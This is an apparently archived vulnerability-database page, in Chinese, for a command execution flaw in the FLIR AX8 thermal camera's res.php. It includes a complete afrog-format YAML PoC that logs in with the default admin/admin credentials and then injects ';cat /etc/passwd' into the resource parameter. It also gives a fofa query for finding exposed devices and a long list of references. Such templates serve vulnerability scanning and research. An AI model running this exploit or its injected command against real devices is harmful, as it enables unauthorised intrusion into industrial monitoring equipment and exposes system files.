---
title: 'flir-ax8-res-php-rce: FLIR-AX8 res.php 后台命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: FLIR AX8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/flir-ax8-res-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/_UXKF-GlyHPx9uIGWj8vpqjmtaqtTQmbIHpflHgUNV1PIWbqwZJJ2pxjXKyLxvS29xqENhsTcIxEDtsOfx8tSHw-1CREJd-iWMymllNP7XyoJ2AvnSNA
references:
- https://github.com/adysec/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AAres.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_45790890/article/details/142499975
- https://avd.aliyun.com/detail?id=AVD-2023-51126
- https://www.ddpoc.com/DVB-2022-3878.html
- https://www.exploit-db.com/exploits/45602
- https://cn-sec.com/archives/1812352.html
- https://nvd.nist.gov/vuln/detail/CVE-2022-37061
- https://www.rapid7.com/db/modules/exploit/linux/http/flir_ax8_unauth_rce_cve_2022_37061/
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://www.zeroscience.mk/advisories/ZSL-2018-5491.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-37061.yaml
- https://vuldb.com/vuln/206727
---

# flir-ax8-res-php-rce: FLIR-AX8 res.php 后台命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_UXKF-GlyHPx9uIGWj8vpqjmtaqtTQmbIHpflHgUNV1PIWbqwZJJ2pxjXKyLxvS29xqENhsTcIxEDtsOfx8tSHw-1CREJd-iWMymllNP7XyoJ2AvnSNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FLIR AX8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FLIR AX8将红外热像仪、可见光相机集成入一种结构小巧、经济实惠的架构中，为关键机电设备的无间断状态监控提供连续的温度监控报警。FLIR AX8系统存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。fofa: app="FLIR-FLIR-AX8"

## PoC

```yaml
id: flir-ax8-res-php-rce

info:
  name: FLIR-AX8 res.php 后台命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    FLIR AX8将红外热像仪、可见光相机集成入一种结构小巧、经济实惠的架构中，为关键机电设备的无间断状态监控提供连续的温度监控报警。FLIR AX8系统存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa: app="FLIR-FLIR-AX8"
  reference:
    - https://mp.weixin.qq.com/s/KT3vLg49I61_j6Q7Rx6Mhg
  tags: default-login,flir,camera,iot
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login/dologin
      body: "user_name=admin&user_password=admin"
    expression: response.status == 200 && response.body.bcontains(b'"success"')
  r1:
    request:
      method: POST
      path: /res.php
      body: "action=node&resource=;cat /etc/passwd"
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_flir-ax8-res-php-rce-flir-ax8-res-php-后台命令执行漏洞.yaml`](../../pocs/2025/2025_flir-ax8-res-php-rce-flir-ax8-res-php-后台命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/flir-ax8-res-php-rce.yaml
- https://github.com/adysec/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AAres.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_45790890/article/details/142499975
- https://avd.aliyun.com/detail?id=AVD-2023-51126
- https://www.ddpoc.com/DVB-2022-3878.html
- https://www.exploit-db.com/exploits/45602
- https://cn-sec.com/archives/1812352.html
- https://nvd.nist.gov/vuln/detail/CVE-2022-37061
- https://www.rapid7.com/db/modules/exploit/linux/http/flir_ax8_unauth_rce_cve_2022_37061/
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://www.zeroscience.mk/advisories/ZSL-2018-5491.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-37061.yaml
- https://vuldb.com/vuln/206727
